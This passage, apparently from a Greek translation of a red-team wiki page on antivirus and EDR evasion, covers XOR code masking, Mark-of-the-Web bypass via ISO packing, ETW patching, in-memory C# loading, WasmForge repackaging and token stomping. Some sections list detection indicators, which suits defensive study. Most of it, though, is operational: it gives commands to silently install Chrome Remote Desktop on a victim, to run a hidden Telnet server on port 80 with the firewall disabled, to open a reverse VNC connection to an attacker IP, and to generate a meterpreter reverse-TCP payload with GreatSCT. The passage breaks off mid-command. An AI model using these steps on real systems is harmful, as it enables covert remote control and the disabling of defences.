Το PoC τοποθετεί ένα κλειδί XOR και εγγραφές 16 byte που περιέχουν έναν δείκτη συνάρτησης με διόρθωση από τον φορτωτή και ένα μήκος χρόνου εκτέλεσης στο `.funcmeta`. Παρότι το πεδίο C είναι `uint32_t`, ο χειριστής προσπελαύνει ένα QWORD στη μετατόπιση εγγραφής `+8`, καταναλώνοντας το μήκος και τα bytes συμπλήρωσής του, και προχωρά στις εγγραφές ανά `0x10`. Τα ονόματα των ενοτήτων PE καταλαμβάνουν μόνο οκτώ byte, επομένως η αναζήτηση χρόνου εκτέλεσης βλέπει το `.funcmet`. Μια εξωτερική ενημέρωση κώδικα προσθέτει ένα εκτελέσιμο `.stub`, αποθηκεύει στο στέλεχος το RVA του παλιού σημείου εισόδου και ανακατευθύνει το `AddressOfEntryPoint`· το PIC στέλεχος λαμβάνει τη βάση της εικόνας από το `gs:[0x60]` → `[PEB+0x10]`, διατρέχει τις εισαγωγές PE32+ για να επιλύσει ένα ήδη εισαγμένο `VirtualProtect` και εκτελείται πριν από το CRT.<sup>[[38]](#references)[[39]](#references)</sup>

Η αρχικοποίηση ορίζει μια τιμή-φρουρό στο `gs:[0xE8]` και καλεί κάθε συνάρτηση μεταδεδομένων. Το μόνιμα αναγνώσιμο προοίμιό της καταγράφει την αρχή της συνάρτησης στο `gs:[0xF0]`, ανιχνεύει την τιμή-φρουρό και παραλείπει το σώμα που παραμένει ακόμη καθαρό. Στη συνέχεια, ο επίλογος χρησιμοποιεί `call handler`· αφού ο χειριστής αποθηκεύσει 13 καταχωρητές (`0x68` byte), η διεύθυνση επιστροφής στο `[rsp+0x68]` είναι το τέλος της μετασχηματισμένης συνάρτησης, οπότε το `end - start` μπορεί να εγγραφεί στην εγγραφή μεταδεδομένων της. Το στέλεχος εκκαθαρίζει την τιμή-φρουρό και μεταπηδά στο `ImageBase + original_entry_point_RVA` αφού καλυφθούν όλα τα σώματα.<sup>[[38]](#references)[[39]](#references)</sup>

Κατά τη διάρκεια μιας κανονικής κλήσης, το προοίμιο καλεί τον ίδιο συμμετρικό χειριστή για να αποκωδικοποιήσει το σώμα. Η τελική διαδρομή περνά στον προσαρτημένο επίλογο, ενώ κάθε προηγούμενη επιστροφή μεταπηδά απευθείας στον κοινόχρηστο χειριστή. Ο κανονικός επίλογος χρησιμοποιεί επίσης `jmp handler` αντί για `call`, ώστε, μετά την εκ νέου κάλυψη, το `ret` του χειριστή να καταναλώνει τη διεύθυνση επιστροφής του αρχικού καλούντος και να διατηρεί το αποτέλεσμα της συνάρτησης στο `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Πρωτογενής μηχανισμός κάλυψης και ενδείξεις ανάλυσης

Ο χειριστής εντοπίζει την τρέχουσα εγγραφή, παραλείπει το σταθερό ορατό προοίμιο ( `0x46` byte σε αυτήν την έκδοση), αλλάζει την υπόλοιπη περιοχή σε `PAGE_EXECUTE_READWRITE`, εφαρμόζει XOR byte προς byte με το χαμηλό byte του κλειδιού και έπειτα την ορίζει σε `PAGE_EXECUTE_READ`. Επομένως, ο ίδιος βρόχος αποκωδικοποιεί κατά την είσοδο και κωδικοποιεί σε κάθε κανονική έξοδο.<sup>[[38]](#references)[[39]](#references)</sup>

Οι ενδείξεις υψηλής διαγνωστικής αξίας για αυτόν τον σχεδιασμό περιλαμβάνουν:<sup>[[38]](#references)[[39]](#references)</sup>

- σημείο εισόδου μέσα σε ένα εκτελέσιμο `.stub` και μια ενότητα `.funcmet` που περιέχει ένα κλειδί μαζί με δείκτες `.text` στους οποίους έχει εφαρμοστεί διόρθωση·
- ανάλυση του PEB, του πίνακα εισαγωγών και του πίνακα ενοτήτων πριν από το CRT, ακολουθούμενη από κλήσεις μέσω κάθε δείκτη μεταδεδομένων·
- πανομοιότυπα προοίμια PIC `call`/`pop` και πολλά σημεία επιστροφής ανακατευθυνόμενα σε έναν χειριστή;
- εγγράφει στα `gs:[0xE8]`, `gs:[0xF0]` και `gs:[0xF8]`, και στη συνέχεια εκτελεί επαναλαμβανόμενες μεταβάσεις `VirtualProtect` και εγγραφές XOR ανά byte σε εκτελέσιμες σελίδες που υποστηρίζονται από το αρχείο εικόνας.

Πρόκειται για αποφυγή σαρωτών μνήμης, όχι για κρυπτογραφική προστασία: το τροποποιημένο αρχείο εξακολουθεί να περιέχει το αρχικό μη κρυπτογραφημένο σώμα, ενώ ένας αποσφαλματωτής μπορεί να σταματήσει στο `VirtualProtect` ή στον βρόχο XOR και να αποτυπώσει την ενεργή συνάρτηση. Το XOR ενός byte, τα αναγνώσιμα μεταδεδομένα και το σταθερό όριο `0x46` καθιστούν επίσης εύκολη την ανάκτηση εκτός σύνδεσης.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Οι θέσεις TEB του PoC είναι τοπικές για κάθε νήμα, αλλά οι τροποποιημένες σελίδες κώδικα ισχύουν για ολόκληρη τη διεργασία. Επομένως, η ταυτόχρονη ή αναδρομική είσοδος μπορεί να εναλλάσσει ξανά τις εντολές ενώ εκτελείται μια άλλη κλήση· οι εξαιρέσεις και οι μη τοπικές έξοδοι μπορούν επίσης να παρακάμψουν την επανακρυπτογράφηση. Μια ανθεκτική υλοποίηση πρέπει να συγχρονίζει τις μεταβάσεις, να επαναφέρει την προστασία που πράγματι επιστράφηκε μέσω του `lpflOldProtect`, να αποφεύγει τα σταθερά μήκη των stub, να ελέγχει τις διαδρομές τόσο των `call` όσο και των `jmp` ως προς την ευθυγράμμιση στοίβας x64 και να καλεί το `FlushInstructionCache` μετά την επανεγγραφή εκτελέσιμων byte. Η Microsoft καθιστά ρητά τον καλούντα υπεύθυνο για τη συνοχή της κρυφής μνήμης εντολών όταν τροποποιείται εκτελέσιμος κώδικας.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen και MoTW

Ίσως να έχετε δει αυτή την οθόνη κατά τη λήψη ορισμένων εκτελέσιμων αρχείων από το διαδίκτυο και την εκτέλεσή τους.

Το Microsoft Defender SmartScreen είναι ένας μηχανισμός ασφαλείας που έχει σχεδιαστεί για να προστατεύει τον τελικό χρήστη από την εκτέλεση δυνητικά κακόβουλων εφαρμογών.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

Το SmartScreen βασίζεται κυρίως στη φήμη: αυτό σημαίνει ότι οι εφαρμογές που δεν έχουν ληφθεί συχνά ενεργοποιούν το SmartScreen, το οποίο ειδοποιεί τον τελικό χρήστη και αποτρέπει την εκτέλεση του αρχείου (αν και το αρχείο μπορεί και πάλι να εκτελεστεί κάνοντας κλικ στις επιλογές «Περισσότερες πληροφορίες» -> «Εκτέλεση ούτως ή άλλως»).

Το **MoTW** (Mark of The Web, «Σήμανση ιστού») είναι μια [εναλλακτική ροή δεδομένων NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) με όνομα Zone.Identifier, η οποία δημιουργείται αυτόματα κατά τη λήψη αρχείων από το διαδίκτυο, μαζί με τη διεύθυνση URL από την οποία έγινε η λήψη.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Έλεγχος της ADS Zone.Identifier για ένα αρχείο που έχει ληφθεί από το διαδίκτυο.</p></figcaption></figure>

> [!TIP]
> Σημειώστε ότι τα εκτελέσιμα αρχεία που έχουν υπογραφεί με ένα **έμπιστο** πιστοποιητικό υπογραφής **δεν ενεργοποιούν το SmartScreen**.

Ένας πολύ αποτελεσματικός τρόπος για να αποτρέψετε την προσθήκη της Mark of The Web στα payload σας είναι να τα συσκευάσετε σε κάποιο είδος περιέκτη, όπως ένα ISO. Αυτό συμβαίνει επειδή η Mark-of-the-Web (MOTW) **δεν μπορεί** να εφαρμοστεί σε τόμους **που δεν είναι NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

Το [**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) είναι ένα εργαλείο που συσκευάζει payload σε περιέκτες εξόδου για να παρακάμπτει τη Mark-of-the-Web.

Παράδειγμα χρήσης:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Ακολουθεί μια επίδειξη παράκαμψης του SmartScreen με συσκευασία payload σε αρχεία ISO μέσω του [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Το Event Tracing for Windows (ETW) είναι ένας ισχυρός μηχανισμός καταγραφής στα Windows, ο οποίος επιτρέπει σε εφαρμογές και στοιχεία συστήματος να **καταγράφουν συμβάντα**. Ωστόσο, μπορεί επίσης να χρησιμοποιηθεί από προϊόντα ασφαλείας για την παρακολούθηση και τον εντοπισμό κακόβουλων δραστηριοτήτων.

Όπως και στην απενεργοποίηση (παράκαμψη) του AMSI, είναι επίσης δυνατό να τροποποιηθεί η συνάρτηση **`EtwEventWrite`** της διεργασίας στον χώρο χρήστη, ώστε να επιστρέφει αμέσως χωρίς να καταγράφει κανένα συμβάν. Αυτό γίνεται με την επιδιόρθωση της συνάρτησης στη μνήμη ώστε να επιστρέφει αμέσως, απενεργοποιώντας ουσιαστικά την καταγραφή ETW για τη συγκεκριμένη διεργασία.

Μπορείτε να βρείτε περισσότερες πληροφορίες στο **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) και στο [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Ανάκλαση συναρμολογήσεων C#

Η φόρτωση δυαδικών αρχείων C# στη μνήμη είναι γνωστή εδώ και αρκετό καιρό και εξακολουθεί να αποτελεί πολύ καλό τρόπο εκτέλεσης των εργαλείων σας μετά την εκμετάλλευση, χωρίς να γίνετε αντιληπτοί από το AV.

Εφόσον το payload θα φορτωθεί απευθείας στη μνήμη χωρίς να αγγίξει τον δίσκο, θα χρειαστεί να ανησυχήσουμε μόνο για την επιδιόρθωση του AMSI για ολόκληρη τη διεργασία.

Τα περισσότερα πλαίσια C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc κ.λπ.) παρέχουν ήδη τη δυνατότητα εκτέλεσης assemblies C# απευθείας στη μνήμη, αλλά υπάρχουν διαφορετικοί τρόποι για να γίνει αυτό:

- **Διακλάδωση\&και εκτέλεση**

Περιλαμβάνει τη **δημιουργία μιας νέας αναλώσιμης διεργασίας**, την εισαγωγή του κακόβουλου κώδικα μετα-εκμετάλλευσης σε αυτήν τη νέα διεργασία, την εκτέλεση του κακόβουλου κώδικά σας και, μόλις ολοκληρωθεί, τον τερματισμό της νέας διεργασίας. Αυτό έχει τόσο πλεονεκτήματα όσο και μειονεκτήματα. Το πλεονέκτημα της μεθόδου διακλάδωσης και εκτέλεσης είναι ότι η εκτέλεση πραγματοποιείται **εκτός** της διεργασίας του implant Beacon μας. Αυτό σημαίνει ότι αν κάτι πάει στραβά ή εντοπιστεί κατά τη μετα-εκμετάλλευση, υπάρχουν **πολύ περισσότερες πιθανότητες** να **επιβιώσει το implant.** Το μειονέκτημα είναι ότι υπάρχουν **περισσότερες πιθανότητες** να εντοπιστείτε από **συμπεριφορικές ανιχνεύσεις**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Ενσωματωμένη**

Πρόκειται για την εισαγωγή του κακόβουλου κώδικα μετα-εκμετάλλευσης **στη δική του διεργασία**. Με αυτόν τον τρόπο, μπορείτε να αποφύγετε τη δημιουργία νέας διεργασίας και τη σάρωσή της από το AV, αλλά το μειονέκτημα είναι ότι αν κάτι πάει στραβά κατά την εκτέλεση του payload σας, υπάρχουν **πολύ περισσότερες πιθανότητες** να **χάσετε το beacon σας** , καθώς μπορεί να καταρρεύσει.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Αν θέλετε να διαβάσετε περισσότερα σχετικά με τη φόρτωση assemblies C#, δείτε αυτό το άρθρο [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) καθώς και το BOF InlineExecute-Assembly τους ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Μπορείτε επίσης να φορτώσετε assemblies C# **από το PowerShell**· δείτε τα [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) και [το βίντεο του S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Επανασυσκευασία εργαλείων .NET σε WebAssembly με NativeAOT (WasmForge)

Οι συνήθεις τεχνικές `execute-assembly` διατηρούν αναγνωρίσιμο MSIL και τελικά αρχικοποιούν ένα CLR. Το **WasmForge** αλλάζει αντί γι’ αυτό το υπόστρωμα εκτέλεσης: μεταφέρει ένα έργο C# στον πειραματικό στόχο WASI NativeAOT-LLVM, το μεταγλωττίζει εκ των προτέρων σε WebAssembly και ενσωματώνει αυτήν την ενότητα σε έναν κεντρικό υπολογιστή Windows PE που βασίζεται στο Wazero. Η διεργασία που προκύπτει δεν χρειάζεται το CLR, το JIT ή τον κεντρικό υπολογιστή `dotnet` του στόχου, επομένως οι κανόνες που βασίζονται αποκλειστικά σε ονόματα managed assemblies, στη φόρτωση CLR, στο AMSI ή στο .NET ETW χάνουν την άμεση ορατότητα. Πρόκειται για τεχνική αποφυγής εντοπισμού/συσκευασίας και όχι για παράκαμψη ορίου προνομίων—ο guest διατηρεί τα δικαιώματα και την παρατηρήσιμη συμπεριφορά του αρχικού εργαλείου στο λειτουργικό σύστημα.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Δημιουργία έργου C#

Η προτεινόμενη διαδρομή δημιουργίας είναι το περιβάλλον Docker του έργου, επειδή περιλαμβάνει το .NET 10 SDK, το workload NativeAOT-LLVM, το WASI SDK 24.0, τον linker και τις εξαρτήσεις υπογραφής. Ένα `.csproj` εντοπίζεται αυτόματα· η εφάπαξ διαδικασία δημιουργίας εκτελεί τη μεταφορά, την επιδιόρθωση συμβατότητας, τη μεταγλώττιση WASM, τη δημιουργία του PE και την υπογραφή.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Για αντιμετώπιση προβλημάτων ή έλεγχο του κώδικα που δημιουργήθηκε, χωρίστε τη διαδικασία σε `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` και ένα τελικό `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. Η εικόνα δημιουργίας χρησιμοποιεί επίσης ένα wrapper `wasm-component-ld`, ώστε να αποφεύγεται η κωδικοποίηση component του WASI Preview 2 και να παράγεται η απλή ενότητα που αναμένει το ενσωματωμένο περιβάλλον εκτέλεσης.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Γεφύρωση C# wasm32 με x64 Win32

Δεν πρόκειται για διαφανή επαναμεταγλώττιση. Το NativeAOT-WASI δεν διαθέτει ή τροποποιεί λειτουργίες BCL που αφορούν τα Windows, ενώ ένας guest wasm32 συνήθως δεσμεύει θέσεις δεικτών τεσσάρων byte, παρότι τα API x64 μπορούν να επιστρέφουν δείκτες οκτώ byte. Το WasmForge αντιμετωπίζει και τα δύο προβλήματα με τα ακόλουθα επίπεδα που δημιουργούνται αυτόματα:<sup>[[44]](#references)</sup>

1. Ένας επιδιορθωτής πηγαίου κώδικα διορθώνει σημασιολογικές διαφορές ειδικά για το AOT και ανακατευθύνει μη υποστηριζόμενες κλήσεις μητρώου, pipes, WMI, ταυτότητας, υπηρεσιών καταλόγου, εκδόσεων αρχείων, LSA και παρόμοιες κλήσεις σε βοηθητικές συναρτήσεις `Wf*`.
2. Ένας σαρωτής P/Invoke δημιουργεί αντιστοιχίσεις `DirectPInvoke` για το NativeAOT, ώστε οι κλήσεις `[DllImport]` να συνδέονται με συνδεδεμένα σύμβολα γέφυρας C αντί να φορτώνουν δυναμικά τη δηλωμένη DLL μέσα στο guest.
3. Οι δείκτες που προορίζονται για τον host χρησιμοποιούν `ulong` στη C# και `uint64_t` στη C. Ένας γενικός dispatcher προωθεί την κλήση στον χειριστή Win32 του host· ένα `out8_mask` επισημαίνει τις πραγματικές θέσεις εξόδου οκτώ byte, των οποίων τα άνω μισά πρέπει να διατηρηθούν. Για εξόδους σε μορφή wasm32 που δεν έχουν επισημανθεί, χρησιμοποιείται προστασία με στιγμιότυπο/επαναφορά, ώστε μια εγγραφή x64 να μην αλλοιώσει τα γειτονικά τέσσερα byte.
4. Ειδικές γέφυρες του host διαχειρίζονται λειτουργίες που δεν μπορούν να ενταχθούν στη γενική αποστολή κλήσεων συστήματος, όπως η πρόσβαση στην cache εισιτηρίων LSA, οι λειτουργίες Kerberos/BCrypt με δομημένα αποτελέσματα, η κίνηση TCP προς KDC και τα ερωτήματα LDAP.

Για παράδειγμα, ένα wrapper για το `version.dll!VerQueryValueW` μεταβιβάζει τέσσερις διευθύνσεις του host και θέτει τα bit 2 και 3 (`0xC`), επειδή ο δείκτης τιμής και το μήκος είναι θέσεις εξόδου οκτώ byte. Το ίδιο το wrapper παραμένει γενικό και μεταβιβάζει το όνομα DLL, το όνομα export, τα ορίσματα και τη μάσκα στο `wf_call_v2`· ο host εκτελεί τη μετάφραση δεικτών και καλεί το εγγενές API.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Περιορισμοί και σημεία εστίασης για τον εντοπισμό

Κώδικας με εκτεταμένη χρήση reflection, δυναμική φόρτωση assembly, αυθαίρετα εγγενή callbacks και σύνθετες δομές x64 που επιστρέφονται στη μνήμη WASM ενδέχεται να εξακολουθούν να απαιτούν επιδιορθώσεις ανά εργαλείο ή να αποτυγχάνουν εντελώς. Τα γενικά sockets του WASI Preview 2 μπορεί επίσης να καταλήγουν σε stubs χωρίς λειτουργικότητα, γι’ αυτό τα υποστηριζόμενα εργαλεία χρησιμοποιούν shims του host ειδικά για το εκάστοτε πρωτόκολλο. Επαληθεύστε κάθε εντολή έναντι μιας εγγενούς έκδοσης αντί να υποθέτετε ότι υπάρχει ισοδυναμία λειτουργιών.<sup>[[44]](#references)[[45]](#references)</sup>

Η τεχνική μετατοπίζει τα τηλεμετρικά ίχνη, αντί να καθιστά το payload αόρατο. Ο εντοπισμός μπορεί να εστιάσει σε PE που περιέχει ή δημιουργεί κατά την εκτέλεση μια μονάδα WASM, σε συμπεριφορά runtime τύπου Wazero, σε ασυνήθιστη εκχώρηση και αντιγραφή μνήμης host/guest, σε γενική απευθείας αποστολή κλήσεων Win32, σε ανωμαλίες υπογραφής και πόρων PE, καθώς και στις κλήσεις API και την κίνηση δικτύου που προκύπτουν. Επομένως, η απουσία συμβάντων φόρτωσης CLR, AMSI ή .NET ETW δεν πρέπει να θεωρείται απόδειξη ότι μια διεργασία είναι ακίνδυνη.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Χρήση άλλων γλωσσών προγραμματισμού

Όπως προτείνεται στο [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), είναι δυνατό να εκτελεστεί κακόβουλος κώδικας σε άλλες γλώσσες, παρέχοντας στον παραβιασμένο υπολογιστή πρόσβαση **στο περιβάλλον διερμηνευτή που είναι εγκατεστημένο στο SMB share που ελέγχει ο επιτιθέμενος**.

Παρέχοντας πρόσβαση στα εκτελέσιμα αρχεία του διερμηνευτή και στο περιβάλλον που βρίσκεται στο SMB share, μπορείτε να **εκτελέσετε αυθαίρετο κώδικα αυτών των γλωσσών στη μνήμη** του παραβιασμένου υπολογιστή.

Το αποθετήριο αναφέρει: Το Defender εξακολουθεί να σαρώνει τα σενάρια, αλλά αξιοποιώντας Go, Java, PHP κ.λπ. έχουμε **μεγαλύτερη ευελιξία για να παρακάμπτουμε στατικές υπογραφές**. Οι δοκιμές με τυχαία, μη συσκοτισμένα σενάρια reverse shell σε αυτές τις γλώσσες ήταν επιτυχείς.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Επαναφιλοξενία WebAssembly για αποφυγή στατικής ανάλυσης

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## TokenStomping

Το token stomping χειραγωγεί το διακριτικό πρόσβασης ενός προϊόντος ασφαλείας, όπως ενός EDR ή AV. Ο περιορισμός των δικαιωμάτων του διακριτικού μπορεί να αφήσει τη διεργασία σε λειτουργία, ενώ την εμποδίζει να εκτελεί προνομιούχες ενέργειες επιθεώρησης ή αποκατάστασης.

Για να το αποτρέψουν, τα Windows θα μπορούσαν να **εμποδίζουν εξωτερικές διεργασίες** να αποκτούν handles για τα διακριτικά διεργασιών ασφαλείας.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Χρήση έμπιστου λογισμικού

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Απομακρυσμένη επιφάνεια εργασίας Chrome

Όπως περιγράφεται σε [**αυτήν την ανάρτηση ιστολογίου**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), είναι εύκολο απλώς να εγκαταστήσετε το Chrome Remote Desktop στον υπολογιστή ενός θύματος και έπειτα να το χρησιμοποιήσετε για να αποκτήσετε τον έλεγχό του και να διατηρήσετε την πρόσβαση:<sup>[[35]](#references)</sup>
1. Κατεβάστε από το https://remotedesktop.google.com/, κάντε κλικ στο «Set up via SSH» και, στη συνέχεια, κάντε κλικ στο αρχείο MSI για Windows, για να το κατεβάσετε.
2. Εκτελέστε σιωπηρά το πρόγραμμα εγκατάστασης στον υπολογιστή του θύματος (απαιτούνται δικαιώματα διαχειριστή): `msiexec /i chromeremotedesktophost.msi /qn`
3. Επιστρέψτε στη σελίδα του Chrome Remote Desktop και κάντε κλικ στο «Next». Στη συνέχεια, ο οδηγός θα σας ζητήσει να εξουσιοδοτήσετε τη σύνδεση· κάντε κλικ στο κουμπί «Authorize» για να συνεχίσετε.
4. Εκτελέστε την παρεχόμενη εντολή με τις απαιτούμενες προσαρμογές: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (η παράμετρος `--pin` ορίζει το PIN χωρίς τη χρήση του γραφικού περιβάλλοντος).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Προηγμένες τεχνικές αποφυγής εντοπισμού

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Η αποφυγή εντοπισμού είναι ένα πολύ περίπλοκο θέμα· μερικές φορές πρέπει να λάβετε υπόψη πολλές διαφορετικές πηγές τηλεμετρίας σε ένα μόνο σύστημα, οπότε είναι σχεδόν αδύνατο να παραμείνετε εντελώς μη εντοπίσιμοι σε ώριμα περιβάλλοντα.

Κάθε περιβάλλον στο οποίο θα επιχειρήσετε έχει τα δικά του δυνατά και αδύνατα σημεία.

Σας συνιστώ θερμά να παρακολουθήσετε αυτήν την ομιλία από τον [@ATTL4S](https://twitter.com/DaniLJ94), για να εξοικειωθείτε με πιο προηγμένες τεχνικές αποφυγής εντοπισμού.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Αυτή είναι επίσης μια εξαιρετική ομιλία από τον [@mariuszbit](https://twitter.com/mariuszbit) σχετικά με την πολυεπίπεδη αποφυγή εντοπισμού.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Παλιές τεχνικές**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Ελέγξτε ποια τμήματα εντοπίζει ως κακόβουλα το Defender**

Μπορείτε να χρησιμοποιήσετε το [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), το οποίο θα **αφαιρεί τμήματα του δυαδικού αρχείου** μέχρι να **εντοπίσει ποιο τμήμα θεωρεί κακόβουλο το Defender** και να σας το υποδείξει.\
Ένα άλλο εργαλείο που κάνει **το ίδιο είναι το** [**avred**](https://github.com/dobin/avred), με διαθέσιμη διαδικτυακή υπηρεσία στο [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Διακομιστής Telnet**

Έως τα Windows 10, όλα τα Windows περιλάμβαναν έναν **διακομιστή Telnet** που μπορούσατε να εγκαταστήσετε (ως διαχειριστής) με την εξής εντολή:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Ρυθμίστε τον ώστε να **εκκινείται** κατά την εκκίνηση του συστήματος και **εκκινήστε** τον τώρα:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Αλλάξτε τη θύρα Telnet** (για απόκρυψη) και απενεργοποιήστε το τείχος προστασίας:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Κατεβάστε το από: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (χρειάζεστε τις λήψεις bin, όχι το πρόγραμμα εγκατάστασης)

**ΣΤΟΝ ΚΕΝΤΡΙΚΟ ΥΠΟΛΟΓΙΣΤΗ**: Εκτελέστε το _**winvnc.exe**_ και διαμορφώστε τον διακομιστή:

- Ενεργοποιήστε την επιλογή _Disable TrayIcon_
- Ορίστε κωδικό πρόσβασης στο _VNC Password_
- Ορίστε έναν κωδικό πρόσβασης στο _View-Only Password_

Στη συνέχεια, μετακινήστε το δυαδικό αρχείο _**winvnc.exe**_ και το **νεοδημιουργημένο** αρχείο _**UltraVNC.ini**_ μέσα στον **υπολογιστή-θύμα**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Αντίστροφη σύνδεση**

Ο **επιτιθέμενος** πρέπει να **εκτελέσει στον** **κεντρικό υπολογιστή** του το δυαδικό αρχείο `vncviewer.exe -listen 5900`, ώστε να είναι **έτοιμο** να δεχτεί μια αντίστροφη **σύνδεση VNC**. Στη συνέχεια, στον **υπολογιστή-θύμα**: Εκκινήστε τον δαίμονα winvnc με την εντολή `winvnc.exe -run` και εκτελέστε `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**ΠΡΟΕΙΔΟΠΟΙΗΣΗ:** Για να διατηρήσετε την απόκρυψη, πρέπει να αποφύγετε ορισμένες ενέργειες

- Μην εκκινείτε το `winvnc` αν εκτελείται ήδη, διαφορετικά θα εμφανιστεί ένα [αναδυόμενο παράθυρο](https://i.imgur.com/1SROTTl.png). Ελέγξτε αν εκτελείται με την εντολή `tasklist | findstr winvnc`
- Μην εκκινείτε το `winvnc` χωρίς το `UltraVNC.ini` στον ίδιο κατάλογο, διαφορετικά θα ανοίξει [το παράθυρο ρυθμίσεων](https://i.imgur.com/rfMQWcf.png)
- Μην εκτελείτε το `winvnc -h` για βοήθεια, διαφορετικά θα εμφανιστεί ένα [αναδυόμενο παράθυρο](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Κατεβάστε το από: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

Μέσα στο GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Τώρα **εκκινήστε τον listener** με την εντολή `msfconsole -r file.rc` και **εκτελέστε** το **ωφέλιμο φορτίο XML** με:

```
